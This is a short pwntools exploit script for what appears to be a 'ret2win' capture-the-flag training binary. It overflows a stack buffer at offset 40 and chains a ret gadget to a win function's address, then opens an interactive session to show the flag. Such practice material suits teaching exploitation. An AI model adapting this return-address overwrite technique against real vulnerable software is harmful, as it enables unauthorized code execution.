#!/usr/bin/env python3
from pwn import *

# Set up the target binary context
elf = context.binary = ELF('./ret2win')

# Define connection (local process)
io = process(elf.path)

# Exploit parameters
offset = 40
ret_gadget = 0x40053e
target_address = 0x400756

# Construct the payload cleanly
payload = flat(
    {offset: [p64(ret_gadget), p64(target_address)]}
)

# Send the payload after the prompt appears
io.sendlineafter(b'please?', payload)

# Switch to interactive mode to view the flag printout
io.interactive()